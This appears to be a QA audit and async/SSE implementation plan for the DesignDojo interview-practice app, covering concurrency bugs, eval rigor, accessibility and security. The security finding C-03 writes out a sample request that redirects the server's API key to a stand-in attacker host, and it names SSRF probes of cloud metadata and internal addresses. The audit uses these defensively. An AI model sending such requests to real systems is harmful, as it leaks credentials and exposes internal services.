# DesignDojo Strict QA Audit & Async + Spec-Compliant SSE Implementation Plan

**Audit Scope:** Full-stack inspection of `backend/src/designdojo/**`, `frontend/src/**`, `evals/**`, `scripts/**`, `docs/**`, `design-system/**`, `.github/workflows/ci.yml`, `Makefile`, and packaging files.  
**Standard Applied:** Staff-level Software Engineering, Security, ML Evaluation Rigor, React/WCAG Accessibility, and WHATWG HTML Living Standard §9.2 (Server-Sent Events).  
**Status:** Read-only audit & architecture plan — no application code modified yet.

---

## Executive Summary & Severity Matrix

| Severity | Count | Primary Risk Areas |
| :--- | :---: | :--- |
| **Critical (P0)** | **5** | Event-loop freeze under `async def`, broken per-request session lock, unauthenticated SSRF + API-key exfiltration via `/api/config`, AI eval methodology/report flaws, `next@14.2.3` critical CVE |
| **High (P1)** | **7** | Broken `0.0ms` trace waterfall + dead `jev.` highlight, frontend refetch loop / broken retry idempotency / race conditions, god files & 17 import-time singletons, zero ARIA/a11y + small touch targets, docs/CI/packaging drift, **QA-Kit contract gaps (`US-East` live defect, `OutputGuard` external-source/unbacked-number gaps, unprovenanced C6 REQs, missing SHA-256 replay test)** |
| **Medium (P2)** | **5** | Per-call `httpx.Client` (no pooling), unbounded SQLite checkpoints + no migrations, swallowed `chmod` exceptions, multi-turn `jev_invoked_cases` telemetry undercounting, dead frontend deps (`clsx`/`tailwind-merge`/`utils.ts`) |

---

# PART I — Strict Software & AI QA Audit

## 1. Critical Findings (P0 — Must Fix Before Public / Competition Deployment)

### C-01 · Event-Loop Freeze: `async def` FastAPI Routes Execute Blocking Sync I/O
- **Category:** Backend Concurrency / Async Architecture
- **Evidence:**
  - `backend/src/designdojo/api/v1/interview.py:21,30,39,48,61`, `api/v1/config.py:15,23`, `api/v1/traces.py:17,34,42,51`, `api/v1/problems.py:15` are all declared `async def`.
  - They invoke synchronous `InterviewService.submit_turn()` (`services/interview_service.py:99`) → `process_turn()` (`graph/builder.py:15`) → `interview_workflow.invoke()` (`graph/builder.py:107`) → **blocking `httpx.Client`** (`llm/client.py:151,204,242`, `llm/openjev_client.py:124-125`), **blocking `sqlite3.connect()`** (`graph/checkpointer.py:25`, `observability/store.py:51`), and **blocking `threading.RLock()`** (`interview_service.py:101`).
- **Why It Matters:** FastAPI runs `async def` handlers directly on the single `asyncio` event loop (unlike `def`, which runs in AnyIO's threadpool). On your planned `uvicorn --workers 1` OCI deployment (`2 OCPU / 10 GB`), **one 20–42s OpenJev turn freezes the entire backend**—`/health`, static files, `/api/traces`, and every other concurrent judge hang completely until the blocking socket returns.
- **Fix:** Convert HTTP/DB/graph layers to true `async`/`await` (see Part II), or immediately convert blocking endpoints to `def` as an interim stopgap until Phase 1–3 of Part II land.

### C-02 · Broken Per-Session Lock (No-Op Concurrency Guard) + Unbounded Lock Leak
- **Category:** Backend Concurrency / DI Bug
- **Evidence:**
  - `backend/src/designdojo/core/dependencies.py:42-46`:
    ```python
    def get_interview_service(chk: InterviewCheckpointer = Depends(get_checkpointer)) -> InterviewService:
        return InterviewService(checkpointer=chk)
    ```
  - `backend/src/designdojo/services/interview_service.py:31-40`: creates `self._session_locks: dict[str, threading.RLock] = {}` per instance.
- **Why It Matters:** FastAPI calls `get_interview_service()` on **every single HTTP request**, constructing a brand-new `InterviewService` with an empty `_session_locks` dictionary. Two simultaneous requests for the same `session_id` therefore acquire **two different locks**—providing zero mutual exclusion. Both execute full LLM/OpenJev calls in parallel before SQLite's `expected_turn` check rejects the loser with `409`. Furthermore, once fixed to a singleton, `_session_locks` leaks memory indefinitely for sessions that never call `DELETE /interview/{id}`.
- **Fix:** Store a single app-scoped `InterviewService` on `app.state` via FastAPI `lifespan`, replace `threading.RLock` with `asyncio.Lock`, and evict idle locks using reference counting or a bounded TTL cache.

### C-03 · Unauthenticated SSRF & Server API-Key Exfiltration via `POST /api/config` (+ Invalid CORS)
- **Category:** Security
- **Evidence:**
  - `backend/src/designdojo/api/v1/config.py:22-28` & `services/config_service.py:62-78`: `POST /api/config` has zero authentication, mutates the global `settings` singleton in memory and persists to `~/.designdojo/config.json`, and accepts an arbitrary `base_url`.
  - `backend/src/designdojo/main.py:30-36`: `allow_origins=cfg.cors_origins_list or ["*"]` paired with `allow_credentials=True`.
- **Why It Matters:**
  1. **API-Key Exfiltration:** On a public OCI host, an attacker can send `POST /api/config` with `{"provider": "openai", "base_url": "https://attacker.tld/v1"}` (omitting `api_key`). The server preserves its real stored `openai_api_key` and sends `Authorization: Bearer <SECRET_KEY>` to `attacker.tld` on the very next turn!
  2. **SSRF:** Arbitrary `base_url` allows probing OCI Instance Metadata (`http://169.254.169.254/opc/v2/...`) or internal VCN services (`10.0.2.x:3306`, `127.0.0.1:8010`).
  3. **CORS Spec Violation:** `allow_origins=["*"]` with `allow_credentials=True` violates the Fetch/CORS specification if `CORS_ORIGINS` is ever left empty.
- **Fix:** Gate `POST /api/config` behind a `ALLOW_RUNTIME_CONFIG_API=false` flag (default `false` in cloud/production; `true` only on localhost `127.0.0.1` for local CLI/desktop users), validate `base_url` against an HTTPS/allowlisted host check (blocking RFC1918/link-local/metadata IPs unless `provider == "ollama"`), or accept per-request BYOK headers that never mutate global `settings`. Never pair `["*"]` with `allow_credentials=True`.

### C-04 · AI Evaluation Methodology, Frozen-Set Contamination & Benchmark Report Discrepancies
- **Category:** AI / ML Rigor
- **Evidence:**
  1. **Heuristic Grader Misdescribed as "LLM-as-a-Judge":** `docs/evals/GRADING.md` describes binary assertions as evaluated by an **LLM-as-a-judge** (the top-level and backend READMEs now state the implemented reality: deterministic Python checkers). In reality, `scripts/run_evals.py` (`3,326` lines) has **`0` calls to `UniversalLLMClient`** and grades assertions via brittle regex/substring heuristics (`invited_next_q`, `asked_resharding`, `picked_threads`).
  2. **Tautological Mock CI:** `backend/src/designdojo/llm/client.py:264-320` (`_generate_canned_analyst_response`) hardcodes exact substring matches from eval cases (e.g., `"expected write volume" in lower and "read-heavy" in lower`) to emit canned replies crafted to satisfy `run_evals.py`. The `49/49` mock CI result therefore validates pure-code routing/plumbing regressions, **not** LLM behavior.
  3. **Frozen-Set Contamination & Zero Held-Out OpenJev Signal:** Gate 3 (`_needs_deep_dive_tiebreak`, `_CACHE_SCALE_CUES`, `_STORAGE_SCHEMA_CUES` in `jev_decider.py:38-132`) was tuned directly after inspecting failures on the **frozen** suite (`SCL-001`, `DAT-002`) and `dev` (`DEV-017`)—violating frozen-set isolation (`docs/evals/DEV-SET.md`). Meanwhile, the blind `held_out` suite had **`jev_invoked_cases = 0/10`**, giving **zero empirical proof** that OpenJev generalizes to unseen boundary cases.
  4. **Statistical Underpowering (`n=1`):** All 6 live A/B artifacts ran `runs_per_case = 1`. Discordant pairs across 49 cases are `n01 = 5` (baseline fail → active pass) vs. `n10 = 1` (`DAT-002` baseline pass → active fail), yielding an exact two-sided **McNemar p-value = `0.2188`** (`p > 0.05`, not statistically significant!). Worse, in `eval_run_frozen_20261129_043326.json`, **`REQ-002` took `2,332 ms` with `jev_scores: null`**—OpenJev did not even fire on `REQ-002` in that run; it passed due to `gemma-4-26b` run-to-run stochastic variance!
  5. **Dead Micro-Benchmark Spec:** `scripts/benchmark_openjev.py:273-275` scores `TRD-1-BUZZ` and `TRD-2-REAL` (`verify_articulated_tradeoff` in `openjev_decisions.yaml:34-38`) as `hybrid_passed = True`, even though `verify_articulated_tradeoff` is **never called anywhere in `jev_decider.py` or `workflow.py`** (dead config!).
  6. **Architecture Overstatement:** `moderator.py:68` states *"Code decides. The LLM renders."* In live mode, `ModeratorNode._evaluate_rules()` branches directly on `TurnAnalysis.intent` and `TurnAnalysis.speaker_domain` produced by **Slot-3 LLM** (`gemma-4-26b`). Code enforces deterministic state-machine policy and invariants, *not* pure-code intent classification.

#### Specific Claims in `docs/benchmarks/OPENJEV_BENCHMARK_REPORT.md` to Correct Before Judging

| Current Claim in Report | Verified Reality from Artifacts | Honest Replacement Wording |
| :--- | :--- | :--- |
| `OpenJev Invocation Rate: 8/49 (16.3%)` | JSON artifacts sum to `jev_invoked_cases = 6/49` (`3+3+0`); `run_evals.py` only inspects final-turn `route.jev_scores` and misses Turn-1 invocations on `DEV-010` / `EDGE-003`. | Fix `run_evals.py` to aggregate `jev_invoked` across **all turns** of multi-turn cases, re-run, and match JSON telemetry exactly. |
| `REQ-002` fixed by Gate 1 in `043326` | In `043326`, `REQ-002` had `jev_scores=null` (`2,332 ms`); Gate 1 vetoed `REQ-002` in the earlier `041828` run and in probe `EXIT-1-REQ002` (`p=0.9933`). | State explicitly: *"In `043326` Slot-3 classified `REQ-002` cleanly on its own; Gate 1 deterministically guards against Slot-3's `early_exit` hallucination (`p=0.9933` in `041828` & `EXIT-1-REQ002`)."* |
| `49/49 = 100%` without variance disclosure | Single-run (`runs_per_case=1`) McNemar `p = 0.2188`; `held_out` had `0/10` OpenJev invocations. | Run `runs_per_case=3` (or `5`) with Wilson/McNemar intervals, add 3–5 boundary cases to `held_out` that actually exercise Gates 1–4, and explicitly disclose `n=1` variance if single-run. |
| `Hybrid 12/12` including `TRD-1/2` | `verify_articulated_tradeoff` is not wired into `jev_decider.py` yet. | Mark `TRD-1/2` clearly as **Standalone OpenJev Capability Probes** (or wire `verify_articulated_tradeoff` into `evidence_worker` first). |
| `~1.5–3.0s INT8` / `<150–300ms GPU` / `zero leaks` | Unmeasured hardware estimates; only 2 RSS points sampled. | Label latency numbers explicitly as **literature-based estimates (not measured on target hardware)** and replace *"zero leaks"* with *"stable RSS (`+4 MiB`) across 61 inferences"*. |

### C-05 · Known Critical & High Security Vulnerabilities in `next@14.2.3`
- **Category:** Frontend Security / Supply Chain
- **Evidence:** `frontend/package.json:14` pins `"next": "14.2.3"`; `npm ci` reported `2 vulnerabilities (1 high, 1 critical)` referencing Next.js security advisories.
- **Fix:** Upgrade `next` to the latest patched `14.2.x` (or `15.x`), run `npm audit` to `0` critical/high, and add `npm audit --audit-level=high` to CI.

---

## 2. High-Severity Findings (P1)

### H-01 · Broken Observability Waterfall (`0.0 ms` Specialist Span) & Dead OpenJev UI Highlight
- **Category:** Backend Observability / Frontend Integration Bug
- **Evidence:**
  - `backend/src/designdojo/graph/builder.py:95-145`: `with trace.span("moderator.decide"):` wraps the **entire** `interview_workflow.invoke(graph_input)` (all workers, TurnAnalyzer, OpenJev, Moderator, Specialist LLM, OutputGuard, post-turn workers). Then lines `139-144` open `with trace.span(f"{speaker}.process"):` solely to call `span.set_attributes(...)`, recording **`0.0 ms`** on every trace!
  - `frontend/src/components/TraceDrawer.tsx:271`: checks `const isJev = k.startsWith("jev.");`, whereas `builder.py:132-135` sets `jev_mode`, `jev_invoked`, `jev_latency_ms`, `jev_applied` (underscores, not dots!). Consequently, **OpenJev spans never highlight in Zen Bamboo** in the Trace UI.
- **Fix:** Emit real per-node spans inside the LangGraph execution (`turn_analyzer`, `openjev.decide`, `moderator.route`, `{speaker}.render`, `output_guard`, `post_turn_workers`) and standardize OpenTelemetry dot-namespacing (`jev.mode`, `jev.invoked`, `jev.latency_ms`, `jev.scores`).

### H-02 · Frontend React Bugs: Refetch Loop, Broken Retry Idempotency, In-Flight Race & Misleading Status Copy
- **Category:** Frontend Correctness & State Management
- **Evidence:**
  1. **Refetch Loop (`frontend/src/app/page.tsx:136-189`):** `fetchTraces` depends on `[fetchTraceDetail, selectedTraceId]`, and the mount `useEffect` depends on `[fetchProblems, fetchConfig, fetchTraces]`. Clicking any trace in `TraceDrawer` changes `selectedTraceId` → recreates `fetchTraces` → **re-fetches `/interview/problems`, `/api/config`, and `/api/traces` on every click!**
  2. **Broken Retry Idempotency (`page.tsx:363`):** `client_turn_id: \`web-${Date.now()}\`` generates a **fresh** ID on retry (`page.tsx:747`). If a 90s client timeout fires right before the backend finishes saving the turn, clicking **Retry** submits a **duplicate turn** instead of hitting the backend's idempotency cache!
  3. **In-Flight Race Condition (`page.tsx:274,347`):** `AbortController` instances are local variables not stored in refs and not aborted on Restart, Back-to-Lobby, or unmount. A slow response from session A can resolve after session B starts and corrupt session B's messages/stage!
  4. **Misleading Status Copy (`page.tsx:734`):** Displays `"Verifying decision gate..."` whenever `elapsedSeconds >= 5`, even when `JEV_MODE=off` and OpenJev never ran.
  5. **God Component (`page.tsx`):** `867` lines and **`35` `useState` hooks** in one component, with stale-closure risk in `syncFromState` (`page.tsx:191-237`).
- **Fix:** Refactor into a `useReducer` state machine (`useInterviewSession`) + dedicated `useTraces` / `useProviderConfig` hooks, store `client_turn_id` on `lastTurnPayloadRef` for true idempotent retries, keep an active `AbortController` / `EventSource` ref aborted on session switch/unmount, and drive phase text from real SSE events (Part II).

### H-03 · Backend God Files, 17 Import-Time Singletons, Duplicated Logic & Personal Defaults
- **Category:** Backend Maintainability & Design Smells
- **Evidence:**
  - **Top 4 God Files (`3,512` lines combined):** `graph/workflow.py` (`1,070` lines), `graph/workers/extractor.py` (`931`), `graph/moderator.py` (`769`), `graph/analyst.py` (`742`).
  - **Duplicated Regex:** `MENTION_RE` defined twice identically (`graph/moderator.py:21-24` and `graph/workers/jev_decider.py:32-35`).
  - **17 Module-Level Mutable Singletons with Import-Time I/O:** `checkpointer = InterviewCheckpointer()` (`checkpointer.py:275`) and `trace_store = LocalTraceStore()` (`store.py:313`) create directories and open SQLite DBs **merely on `import`**—breaking isolated tests and complicating cloud DB configuration.
  - **Dead/Personal Config Defaults:** `config.py:185` hardcodes personal tailnet hostname `jev_base_url: str = "http://ryan-a1:8010"` (should default to `"http://127.0.0.1:8010"`); legacy `use_jev_moderator` coexists with `jev_mode`; `interview_service.py:62` still emits `"🥋"` emoji in opening text (violating `MASTER.md §7`).
- **Fix:** Extract `MENTION_RE` into `constants/guardrails.py`, split `workflow.py` speaker nodes into `graph/nodes/`, construct stateful singletons lazily inside FastAPI `lifespan`, default `jev_base_url` to `http://127.0.0.1:8010`, and deprecate `use_jev_moderator`.

### H-04 · Frontend Accessibility Gaps & Missing CI Quality Gates
- **Category:** Frontend A11y & DevEx
- **Evidence:**
  - `0` occurrences across `frontend/src/**` of `role="dialog"`, `aria-modal`, `aria-live`, or `aria-activedescendant`.
  - Icon-only buttons (`page.tsx`, `TraceDrawer.tsx`, `ConfigModal.tsx`, `ScorecardModal.tsx`) use only `title` (ignored by many screen readers) with no `aria-label` and no modal focus trap.
  - Touch targets (`w-8 h-8` = `32px`, `h-7` = `28px`) violate `design-system/designdojo/MASTER.md §8` (`>= 44×44px`).
  - `text-slate-600` (`#475569`) on `#080A0F` yields ~`2.4:1` contrast (fails WCAG AA `4.5:1`).
  - Missing `.eslintrc.json` (`npm run lint` prompts interactively), zero frontend tests (Vitest/RTL/Playwright), and `.github/workflows/ci.yml` omits `npx tsc --noEmit` and `npm run lint`.
- **Fix:** Add `role="dialog"`, `aria-modal="true"`, `aria-labelledby`, focus trap, `aria-live="polite"` on the chat log, `aria-label` on icon buttons, bump subtle text to `text-slate-400`/`#94A3B8` (`6.5:1` contrast), add `.eslintrc.json` + Vitest tests, and wire them into `ci.yml`.

### H-05 · Documentation Drift, Missing `Dockerfile`, & Packaging Duplication
- **Category:** Docs & Repo Hygiene
- **Evidence — Verified Drift Matrix:**

| Artifact / File | What It Claims | Actual Codebase Reality |
| :--- | :--- | :--- |
| `README.md:18,76` | `27-case frozen suite (v1.1)`, 3 problems | `17` frozen cases, `4` problems (`vietnam-toll-network` missing from README) |
| `backend/README.md` | Near-duplicate of root `README.md` (`17-case`, missing `vietnam-toll-network`) | Out-of-sync duplicate — delete or reduce to 20-line pointer |
| `Makefile:57,11,29` | `"Run 54 unit tests"`, `podman --user root`, `python3.11`, image `ghcr.io/andexenn/designdojo/backend:latest` | `178` unit tests; **no `Dockerfile`/`Containerfile` exists anywhere in repo**; Unix `find`/`rm` breaks on Windows |
| `.github/workflows/ci.yml:63,66` | `"Dev Eval Suite (12 cases)"`, `"Held-Out Blind Suite (5 cases)"`, Python `3.12` | Actual counts: `22` dev cases, `10` held-out cases |
| `backend/requirements.txt` | Lists `ruff`, `pytest`, `pytest-asyncio` alongside runtime deps | Duplicates `pyproject.toml` and mixes dev tools into prod requirements |
| `design-system/designdojo/MASTER.md` & `pages/*.md` | Specifies React Flow canvas, Web Speech voice input, Web Audio sounds, 3D Spline lobby, session resume drawer, radial Jev ring, QR PDF export | **None implemented** (`reactflow` not in `package.json`) — label clearly as *Roadmap / Future Vision* vs *Implemented* |
| `docs/archive/FOR_CLAUDE_REVIEW.md` | Duplicates `DesignDojo-Description.md` + `DesignDojo-Build-Plan.md` | Now archived under `docs/archive/` (keep excluded from judge-facing root) |

- **Secret Hygiene Check:** Good news — zero real API keys are tracked in Git (`backend/.env` is properly git-ignored; hits in `backend/tests/test_config.py:88,143` are fake test strings `sk-ant-1234567890a...`). However, `docs/benchmarks/OPENJEV_BENCHMARK_REPORT.md` and `.env.example` expose internal tailnet hostname `ryan-a1` and `llm.uit.edu.vn`; parameterize defaults in `.env.example` before public release.

### H-06 · Model-Independent QA-Kit Contract Gaps (Verified Live Against Codebase)
- **Category:** Guardrails, Stage Gates, Problem Config Hygiene & Replay Determinism
- **Evidence (Cross-Checked Live):**
  1. **Live Config Presumption Defect in `data/problems/url-shortener.json`:** `question_bank.scalability_skeptic` still contains `"If US-East just died, what does the user see — and is multi-region active-active..."` even though **no config field defines `US-East`** (`find_question_presumptions` triggers immediately!).
  2. **`OutputGuard` Missing External-Source & Universal Unbacked-Number Checks (`backend/src/designdojo/graph/output_guard.py:126-160`):**
     - `OutputGuard` has **zero checks** blocking external citations (`"according to"`, `"Hello Interview"`, `"Alex Xu"`, `"Bitly uses"`, `"in the real world"`, `"Wikipedia"`).
     - `INVENTED_SPEC_RE` (`output_guard.py:155-159`) only runs when `active_skill == "deny_out_of_bank"`. On `answer_from_bank` or general specialist replies, an LLM can hallucinate an unbacked number (e.g., `99.99%` when the brief says `99.9%`) and slip past `missing_tokens`!
  3. **C6 Anti-Threshold-Riding Gap (`backend/src/designdojo/tools/moderator_tools.py:43-57`):** `count_substantive_requirements()` counts plain strings in `state.requirements.functional` / `scaleEstimates` without verifying **provenance** (`brief:*` or candidate-stated `basis`), leaving C6 gates susceptible to unprovenanced REQ-flooding.
  4. **Missing C9 Purity / Turn-Order Signal & End-to-End Replay Hash Tests:** No automated test currently asserts that `evaluate_session_scores()` is pure (non-mutating, zero-safe, identical SHA-256 hash), enforces idempotent collision reconciliation, tracks turn-order (`asked_scale_before_storage_design`), or proves end-to-end multi-turn SHA-256 replay determinism with the LLM stubbed.
- **Fix:** Wire all 6 QA-Kit invariants directly into DesignDojo's **real** production classes (see Part III below — do **not** add parallel disconnected toy files).

---

## 3. Medium-Severity Findings (P2)

1. **No HTTP Connection Pooling (`llm/client.py:151,204,242`, `llm/openjev_client.py:124-125`):** Creates and tears down a brand-new `httpx.Client` (full TCP + TLS handshake) on every single LLM and OpenJev request.
2. **SQLite Growth & Schema Hygiene (`checkpointer.py`, `observability/store.py`):** Opens a new SQLite connection per query, stores full `InterviewState` JSON snapshots on every turn with no automatic retention trigger, has no `PRAGMA user_version` schema migrations, and swallows 4 `chmod` `except Exception: pass` blocks (`store.py:24,36,91,130`) plus `workflow.py:91` and `config.py:42`.
3. **Multi-Turn `jev_invoked_cases` Undercount (`scripts/run_evals.py`):** Only inspects `route.jev_scores` on the **final** turn of a case, missing Turn-1 OpenJev invocations on multi-turn cases (`DEV-010`, `EDGE-003`).
4. **Unused Frontend Code & Dependencies:** `clsx`, `tailwind-merge`, and `frontend/src/lib/utils.ts` are installed/present (`package.json:12,17`) with `0` imports across `frontend/src/**`.
5. **Unhandled Clipboard Promise (`TraceDrawer.tsx:66`):** `navigator.clipboard.writeText(...)` lacks `try/catch` (throws in non-HTTPS contexts or denied permissions).

---

# PART II — Full Async & Strict WHATWG `EventSource` SSE Implementation Plan

## 1. Architectural Choice: Strict Native `EventSource` vs. `fetch()` Stream

Per the **WHATWG HTML Living Standard (§9.2 Server-Sent Events)**:
- The browser's native `new EventSource(url)` interface **only issues HTTP `GET` requests**. It **cannot** send a `POST` JSON request body (`user_message`, `whiteboard`, `action`) and **cannot** attach arbitrary custom request headers (such as `Authorization`).
- However, native `EventSource` provides built-in **automatic reconnection** (`retry: <ms>`), automatic **`Last-Event-ID`** resumption, strict UTF-8 stream framing, and deterministic shutdown on HTTP **`204 No Content`**.

### Recommended Design: Two-Step Command + Native `EventSource` Stream
This satisfies **both** clean REST semantics (no PII/whiteboard in query strings!) **and** 100% strict compliance with the browser's native `EventSource` API:

```mermaid
sequenceDiagram
    autonumber
    participant FE as Frontend (Native EventSource)
    participant API as FastAPI (Async ASGI)
    participant B as TurnEventBroker (Ring Buffer)
    participant LG as Async LangGraph + OpenJev

    FE->>API: POST /interview/{sid}/turns (JSON body + client_turn_id)
    API->>API: Acquire per-session asyncio.Lock + check idempotency
    API->>B: Create TurnRun(run_id) + spawn asyncio.Task
    API-->>FE: 202 Accepted { run_id, stream_url }

    FE->>API: GET /interview/{sid}/turns/{run_id}/events<br/>Accept: text/event-stream (no-store)
    API-->>FE: 200 OK · Content-Type: text/event-stream; charset=utf-8<br/>Cache-Control: no-cache, no-store, no-transform · X-Accel-Buffering: no
    API-->>FE: retry: 3000\n\n

    LG->>B: emit(id=1, event="phase", {step:"analyzing"})
    B-->>FE: id: 1\nevent: phase\ndata: {"step":"analyzing"}\n\n

    opt Selective OpenJev Gate Triggered
        LG->>B: emit(id=2, event="phase", {step:"verifying", gate:"verify_early_exit"})
        B-->>FE: id: 2\nevent: phase\ndata: {"step":"verifying",...}\n\n
        Note over API,FE: : keepalive\n\n every 15s during 20s CPU NLI check
        LG->>B: emit(id=3, event="jev_verified", {scores, applied})
        B-->>FE: id: 3\nevent: jev_verified\ndata: {...}\n\n
    end

    LG->>B: emit(id=4, event="routed", {speaker, stage, transition})
    B-->>FE: id: 4\nevent: routed\ndata: {...}\n\n

    LG->>B: Slot-1 Draft + OutputGuard Verification (C1/C2/C9 fence)
    LG->>B: emit(id=5..k, event="token", {delta}) [Post-Guard Safe!]
    B-->>FE: id: 5..k\nevent: token\ndata: {"delta":"..."}\n\n

    LG->>B: Save async checkpoint + trace -> emit(id=N, event="done", TurnResponse)
    B-->>FE: id: N\nevent: done\ndata: {session_id, speaker, response, state}\n\n
    FE->>FE: es.close()

    Note over FE,API: If network drops mid-turn: browser auto-reconnects with<br/>Last-Event-ID: 3 -> server replays events 4..N seamlessly!<br/>If reconnected after TTL/completion -> 204 No Content (stops retry loop).
```

> **Why this beats raw LLM token streaming:** Because DesignDojo enforces **`OutputGuard` (C1/C2/C9 leak/word-count fence)** after Slot-1 renders, emitting live `phase` / `jev_verified` / `routed` events gives instant `<100 ms` responsiveness and full visibility into OpenJev verification, while `token` chunks stream **only after `OutputGuard` clears the reply**—guaranteeing zero retracted prompt leaks on screen!

---

## 2. Strict WHATWG `EventSource` Header & Wire-Format Specification

Every SSE response from `GET /interview/{session_id}/turns/{run_id}/events` MUST enforce these exact headers and framing rules:

### 2.1 Mandatory HTTP Headers

| Direction | Header | Exact Value / Rule | Why It Is Mandatory (WHATWG §9.2 & Proxy Reality) |
| :--- | :--- | :--- | :--- |
| **Response** | `Content-Type` | `text/event-stream; charset=utf-8` | **Strict spec requirement.** Any other MIME type causes `EventSource` to *fail the connection* (`readyState = CLOSED`, no retry). Spec mandates UTF-8 decoding only. |
| **Response** | `Cache-Control` | `no-cache, no-store, no-transform` | Matches WHATWG fetch `cache mode = "no-store"`. `no-transform` stops proxies/CDNs from applying chunk-buffering gzip compression over SSE frames. |
| **Response** | `X-Accel-Buffering` | `no` | Disables response buffering in Nginx / reverse proxies so frames flush immediately. (In Caddy, also set `flush_interval -1` on the SSE route!) |
| **Response** | `Connection` | *Omit on HTTP/2; `keep-alive` only on HTTP/1.1* | RFC 9113 forbids hop-by-hop `Connection` header in HTTP/2 responses (Caddy/Cloudflare may reject or strip it). Let Uvicorn/Hypercorn negotiate transport connection lifetime. |
| **Response (CORS)** | `Access-Control-Allow-Origin` | Explicit origin from `CORS_ORIGINS` (never `*` with credentials) | Required when FE & BE are on separate origins. |
| **Response (CORS)** | `Access-Control-Allow-Headers` | `Last-Event-ID, Cache-Control, Content-Type` | Browser sends `Last-Event-ID` on reconnect; CORS preflight/policies must permit it. |
| **Request (Client)** | `Accept` | `text/event-stream` | Sent automatically by `EventSource`. Server validates it is compatible (`text/event-stream` or `*/*`, else `406 Not Acceptable`). |
| **Request (Client)** | `Last-Event-ID` | `<monotonic integer id>` | Sent automatically by `EventSource` on reconnect. Server replays buffered events where `event.id > int(last_event_id)` without re-running the LLM! |
| **Response (Terminal)** | HTTP Status `204` | `204 No Content` (empty body) | **Strict WHATWG §9.2 signal:** if a client reconnects to an already-finished/expired `run_id` after receiving the final event, returning `204` tells `EventSource` to **permanently stop reconnecting**. |
| **Response (Fatal)** | HTTP Status `404` / `401` | Standard error status (NOT `text/event-stream`) | Triggers `EventSource` *fail the connection* immediately (`readyState = CLOSED`, no infinite retry storm). |

### 2.2 Strict Wire Framing Rules (WHATWG §9.2.6)
1. **UTF-8 Only, `\n` Line Endings:** Format every event strictly as:
   ```text
   id: 4
   event: routed
   data: {"speaker":"skeptic","stage":"DEEP_DIVE"}

   ```
2. **Initial Retry Directive:** First bytes sent on stream open: `retry: 3000\n\n` (3s reconnect backoff).
3. **Single-Line JSON Payloads:** Serialize `data` with `json.dumps(payload, separators=(",", ":"), ensure_ascii=False)`—guaranteed no raw `\r` or `\n` breaks inside `data:`. (Never interpolate raw unescaped strings into `data:` lines.)
4. **15-Second Heartbeat Comments:** Emit `: keepalive\n\n` every `15s` when idle (comments starting with `:` are ignored by `EventSource` per spec and keep Caddy/OCI/Cloudflare connections alive across 20–42s OpenJev ARM CPU turns).
5. **Client Disconnect Awareness:** Check `await request.is_disconnected()` between yields so dropped browser tabs release generator resources cleanly (while the background `asyncio.Task` finishes saving the turn checkpoint atomically so `Last-Event-ID` / idempotency stays consistent!).

---

## 3. Phased Async & SSE Refactor Plan

### Phase 1 — Async HTTP Clients with Lifespan Connection Pooling (Fixes C-01 & P2-1)
- **`backend/src/designdojo/llm/client.py`:**
  - Add `async def agenerate(...)` using a shared `httpx.AsyncClient` managed via FastAPI `lifespan` (`limits=httpx.Limits(max_connections=30, max_keepalive_connections=15)`), supporting OpenAI-compatible, Anthropic, Gemini, Ollama, and Mock asynchronously.
  - Retain synchronous `generate()` strictly for offline CLI/eval scripts (`cli_interview.py`, `run_evals.py`).
- **`backend/src/designdojo/llm/openjev_client.py`:**
  - Add `async def ahealth()`, `async def apredict()`, `async def adecide()` sharing a pooled `httpx.AsyncClient` + `asyncio.Lock` around circuit-breaker state transitions.
  - Fix default `jev_base_url` in `config.py` from `"http://ryan-a1:8010"` → `"http://127.0.0.1:8010"`.

### Phase 2 — App-Scoped Lifespan DI, Async Locks & Async Persistence (Fixes C-01, C-02, C-03, H-03)
- **`backend/src/designdojo/main.py` & `core/dependencies.py`:**
  - Introduce FastAPI `lifespan(app)` context manager initializing:
    - Shared `httpx.AsyncClient` pools (closed cleanly on shutdown)
    - Single app-scoped `InterviewCheckpointer`, `LocalTraceStore`, `InterviewService`, and `TurnEventBroker` stored on `app.state` (eliminating import-time DB file creation and fixing the broken per-request `InterviewService` lock!).
  - Replace `threading.RLock` in `InterviewService` with a **reference-counted `asyncio.Lock` registry** (`_acquire_session_lock(session_id)` async context manager that auto-evicts unused locks when waiters drop to `0`—zero memory leak!).
  - Harden `POST /api/config` behind `allow_runtime_config_api: bool = False` (or localhost-only guard) + SSRF URL validation, and fix `CORS` wildcard + credentials conflict.
- **`backend/src/designdojo/graph/checkpointer.py` & `observability/store.py`:**
  - Add async methods (`asave_state`, `aget_latest_state`, `aget_idempotent_turn`, `asave_idempotent_turn`, `asave_trace`) using **`aiosqlite`** (already in `backend/pyproject.toml:21`!) so DB I/O never touches the event loop thread.

### Phase 3 — Async LangGraph Pipeline, Accurate Per-Node Tracing & Event Hooks (Fixes H-01)
- **`backend/src/designdojo/graph/workers/` & `graph/workflow.py`:**
  - Add async worker entrypoints (`turn_analyzer.aanalyze`, `jev_decider.aevaluate`, `translator_worker.atranslate_to_english`, `panel_renderer.arender_speaker`).
  - Convert LangGraph nodes (`pre_turn_workers_node`, specialist speaker nodes) to `async def` and accept an optional `event_sink: Callable[[str, dict[str, Any]], Awaitable[None]]` via LangGraph `RunnableConfig["configurable"]`.
  - Fix **`graph/builder.py:95-145`** by creating **real nested spans** for each pipeline stage (`translator`, `turn_analyzer`, `openjev.decide`, `moderator.route`, `{speaker}.render`, `output_guard`, `post_turn_workers`) and emitting dot-namespaced `jev.mode`, `jev.invoked`, `jev.latency_ms`, `jev.scores`, `jev.applied` attributes so `TraceDrawer` displays accurate waterfalls and Zen Bamboo OpenJev highlights!
  - Remove duplicated `MENTION_RE` (import from `constants/guardrails.py`) and strip `"🥋"` emoji from `interview_service.py:62`.

### Phase 4 — `TurnEventBroker` & Strict SSE Endpoints (`api/v1/interview.py`)
- **`backend/src/designdojo/services/turn_broker.py` (new):**
  - Stores active & recently completed `TurnRun` records (bounded ring buffer of `SSEEvent(id: int, event: str, data: dict)`, `asyncio.Condition`, `completed: bool`, `expires_at` = 5 min TTL).
  - Idempotent on `(session_id, client_turn_id)`: re-posting the same `client_turn_id` while a run is active returns the **same `run_id`** so reconnects/retries attach to the live stream instead of launching a duplicate LLM call!
- **`backend/src/designdojo/api/v1/interview.py`:**
  - `POST /interview/{session_id}/turns` → returns `202 Accepted` with `{"run_id": "...", "stream_url": "/interview/{session_id}/turns/{run_id}/events"}`.
